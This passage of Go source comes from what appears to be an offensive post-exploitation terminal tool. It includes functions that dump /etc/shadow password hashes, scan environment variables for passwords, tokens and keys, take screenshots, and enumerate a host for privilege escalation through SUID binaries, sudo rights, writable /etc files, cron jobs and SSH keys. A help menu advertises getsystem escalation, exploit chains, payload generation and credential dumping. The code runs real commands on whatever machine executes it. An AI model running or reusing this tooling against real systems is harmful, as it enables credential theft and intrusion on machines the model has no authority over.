	cs.printf("\n%s[*] Scanning for credentials in environment...%s\n", Yellow, Reset)
	for _, env := range os.Environ() {
		lower := strings.ToLower(env)
		if strings.Contains(lower, "password") || strings.Contains(lower, "secret") ||
			strings.Contains(lower, "token") || strings.Contains(lower, "key") {
			parts := strings.SplitN(env, "=", 2)
			if len(parts) == 2 && len(parts[1]) > 0 {
				cs.printf("  %s%s%s (value hidden)\n", Red+"!"+Reset+" ", Bold, parts[0])
			}
		}
	}
}

func (cs *ComputerScreen) doSu(parts []string) {
	if len(parts) < 2 {
		cs.printf("%sUsage: su <username>%s\n", Yellow, Reset)
		return
	}
	targetUser := parts[1]
	if cs.Privilege >= PrivRoot {
		currentUser := cs.User
		cs.User = targetUser
		if targetUser == "root" {
			cs.Privilege = PrivRoot
		}
		cs.printf("%sSwitched from %s to %s%s\n", Green, currentUser, targetUser, Reset)
	} else {
		cs.printf("%s%sPermission denied. Need root access.%s\n", Red, Bold, Reset)
	}
}

func (cs *ComputerScreen) takeScreenshot() {
	cs.printf("%s[*] Capturing screenshot...%s\n", Yellow, Reset)

	cmds := []struct {
		bin  string
		args []string
	}{
		{"import", []string{"-window", "root", "/tmp/alfannan_screen.png"}},
		{"gnome-screenshot", []string{"-f", "/tmp/alfannan_screen.png"}},
		{"scrot", []string{"/tmp/alfannan_screen.png"}},
		{"maim", []string{"/tmp/alfannan_screen.png"}},
	}

	for _, c := range cmds {
		err := exec.Command(c.bin, c.args...).Run()
		if err == nil {
			cs.printf("%s[✓] Screenshot saved: /tmp/alfannan_screen.png%s\n", Green, Reset)
			return
		}
	}
	cs.printf("%s[-] No screenshot tool available%s\n", BrightBlack, Reset)
}

func (cs *ComputerScreen) doHashDump() {
	cs.printf("%s[*] Dumping password hashes...%s\n", Yellow, Reset)
	time.Sleep(500 * time.Millisecond)

	if cs.Privilege >= PrivRoot {
		out := cs.ExecuteSystemCmd("cat /etc/shadow 2>/dev/null | grep -v '^\\s*#' | grep -v '^$' | head -20")
		if out != "" {
			cs.printf("%s[✓] Shadow file accessible:%s\n", Green, Reset)
			for _, line := range strings.Split(out, "\n") {
				parts := strings.SplitN(line, ":", 2)
				if len(parts) == 2 {
					cs.printf("  %s%s:%s%s%s\n", Red, parts[0], BrightBlack, parts[1][:min(40, len(parts[1]))]+"...", Reset)
				}
			}
		}
	} else {
		cs.printf("%s%s[!] Need root access. Use 'getsystem' first.%s\n", Red, Bold, Reset)
	}
}

func (cs *ComputerScreen) doEnum() {
	cs.printf("\n%s%s╔══════════════════════════════════════════╗%s\n", Bold, Cyan, Reset)
	cs.printf("%s%s║           SYSTEM ENUMERATION              ║%s\n", Bold, Cyan, Reset)
	cs.printf("%s%s╚══════════════════════════════════════════╝%s\n", Bold, Cyan, Reset)
	cs.printf("\n")

	checks := []struct {
		name string
		cmd  string
	}{
		{"OS Info", "cat /etc/os-release 2>/dev/null | head -3 || uname -a"},
		{"Current User", "whoami"},
		{"User ID", "id"},
		{"Hostname", "hostname"},
		{"Kernel", "uname -r"},
		{"Uptime", "uptime"},
		{"Listening Ports", "ss -tlnp 2>/dev/null | head -10"},
		{"Network", "ip addr 2>/dev/null | grep inet | head -10"},
		{"Processes", "ps aux 2>/dev/null | grep -E '(root|www-data)' | head -15"},
		{"SUID Binaries", "find / -perm -4000 -type f 2>/dev/null | head -15"},
		{"Cron Jobs", "ls -la /etc/cron* 2>/dev/null; cat /etc/crontab 2>/dev/null"},
		{"Docker", "docker ps 2>/dev/null"},
		{"Sudo Privileges", "sudo -l 2>/dev/null | head -20"},
		{"Writable Files", "find /etc -writable -type f 2>/dev/null | head -10"},
		{"SSH Keys", "ls -la ~/.ssh/ 2>/dev/null"},
	}

	for i, check := range checks {
		out := cs.ExecuteSystemCmd(check.cmd)
		cs.printf("  %s%s%s\n", Bold+White, check.name, Reset)
		if out != "" {
			lines := strings.Split(out, "\n")
			for _, line := range lines {
				if line != "" {
					cs.printf("    %s%s%s\n", Cyan, line, Reset)
				}
			}
		} else {
			cs.printf("    %s(N/A)%s\n", BrightBlack, Reset)
		}
		if i < len(checks)-1 {
			fmt.Println()
		}
	}
}

func (cs *ComputerScreen) showHelp() {
	cs.printf("\n%s%s╔══════════════════════════════════════════╗%s\n", Bold, Cyan, Reset)
	cs.printf("%s%s║             COMMAND REFERENCE             ║%s\n", Bold, Cyan, Reset)
	cs.printf("%s%s╚══════════════════════════════════════════╝%s\n", Bold, Cyan, Reset)
	cs.printf("\n")

	cmds := []struct {
		cmd      string
		desc     string
		category string
	}{
		{"help, ?", "Show this help", "General"},
		{"exit, quit", "Exit terminal", "General"},
		{"clear, cls", "Clear screen", "General"},
		{"status, info", "Show connection info", "General"},
		{"banner", "Redisplay banner", "General"},

		{"id", "Show user ID", "System"},
		{"whoami", "Show current user", "System"},
		{"hostname", "Show hostname", "System"},
		{"uname -a", "Show system info", "System"},
		{"uptime", "Show uptime", "System"},
		{"ps", "List processes", "System"},
		{"df -h", "Disk usage", "System"},
		{"free -h", "Memory usage", "System"},

		{"ls <path>", "List directory", "Filesystem"},
		{"cd <dir>", "Change directory", "Filesystem"},
		{"pwd", "Print working dir", "Filesystem"},
		{"cat <file>", "Read file", "Filesystem"},
		{"head <file>", "First lines", "Filesystem"},
		{"tail <file>", "Last lines", "Filesystem"},
		{"find <path>", "Find files", "Filesystem"},
		{"grep <pat> <f>", "Search files", "Filesystem"},
		{"chmod <mode> <f>", "Change permissions", "Filesystem"},
		{"mkdir <dir>", "Create directory", "Filesystem"},
		{"rm <file>", "Remove file", "Filesystem"},
		{"upload <l> <r>", "Upload file", "Filesystem"},
		{"download <r> [l]", "Download file", "Filesystem"},

		{"getsystem", "Escalate to root/admin", "Exploitation"},
		{"root, admin", "Alias for getsystem", "Exploitation"},
		{"elevate, privesc", "Alias for getsystem", "Exploitation"},
		{"su <user>", "Switch user", "Exploitation"},
		{"sudo <cmd>", "Run as root", "Exploitation"},
		{"exploit [type]", "Run exploit chain", "Exploitation"},
		{"scan [target]", "Scan target", "Exploitation"},
		{"payload [type]", "Generate payloads", "Exploitation"},
		{"connect <host>", "Connect to target", "Exploitation"},

		{"dump, creds", "Dump credentials", "Post-Exploit"},
		{"hashdump", "Dump password hashes", "Post-Exploit"},
		{"enum", "Enumerate system", "Post-Exploit"},
		{"screenshot", "Take screenshot", "Post-Exploit"},

		{"ip / ifconfig", "Network info", "Network"},
		{"netstat / net", "Listening ports", "Network"},
		{"route", "Routing table", "Network"},
		{"ping <host>", "Ping host", "Network"},
		{"nc <host> <p>", "Netcat connect", "Network"},
		{"curl <url>", "HTTP request", "Network"},
		{"wget <url>", "Download file", "Network"},

		{"docker <cmd>", "Docker commands", "Containers"},
		{"kubectl <cmd>", "Kubernetes cmds", "Containers"},

		{"history", "Show command history", "Other"},
		{"echo <text>", "Print text", "Other"},
		{"date", "Show date/time", "Other"},
		{"which <cmd>", "Locate command", "Other"},
		{"export K=V", "Set env variable", "Other"},
		{"env", "Show environment", "Other"},
		{"service <s>", "Service control", "Other"},
		{"systemctl <s>", "Systemd control", "Other"},
		{"nmap <target>", "Port scanning", "Other"},
		{"python, perl..", "Run script", "Other"},
	}

	lastCat := ""
	for _, c := range cmds {
		if c.category != lastCat {
			if lastCat != "" {
				fmt.Println()
			}
			cs.printf("  %s%s%s\n", Bold+White, c.category, Reset)
			cs.printf("  %s%s%s\n", BrightBlack, strings.Repeat("─", 50), Reset)
			lastCat = c.category
		}
		cs.printf("  %s%-22s%s %s\n", Green, c.cmd, Reset, BrightBlack+c.desc+Reset)
	}
	fmt.Println()
}

func (cs *ComputerScreen) Interactive() {
	cs.Boot()

	for {
		fmt.Print(ComputerColor("  "))
		fmt.Print(cs.promptString())

		if !cs.Scanner.Scan() {
			break
		}
		input := cs.Scanner.Text()

		if cs.RunCommand(input) {
			break
		}
	}

	cs.printf("\n%sSession terminated.%s\n", Yellow, Reset)
}

func ComputerColor(text string) string {
	return RedTeam["matrix"] + text + Reset
}

func stripANSI(s string) string {
	result := ""
	inEscape := false
	for _, ch := range s {
		if ch == '\033' {
			inEscape = true
			continue
		}
		if inEscape {
			if ch == 'm' {
				inEscape = false
			}
			continue
		}
		result += string(ch)
	}
	return result
}

func pathSplit(p string) (string, string) {
	idx := strings.LastIndex(p, "/")
	if idx == -1 {
		return ".", p
	}
	return p[:idx], p[idx+1:]
}

func wrapText(s string, width int) []string {
	var lines []string
	for len(s) > width {
		idx := strings.LastIndex(s[:width], " ")
		if idx == -1 {
			idx = width
		}
		lines = append(lines, s[:idx])
		s = s[idx:]
		s = strings.TrimLeft(s, " ")
	}
	if s != "" {
		lines = append(lines, s)
	}
	return lines
}
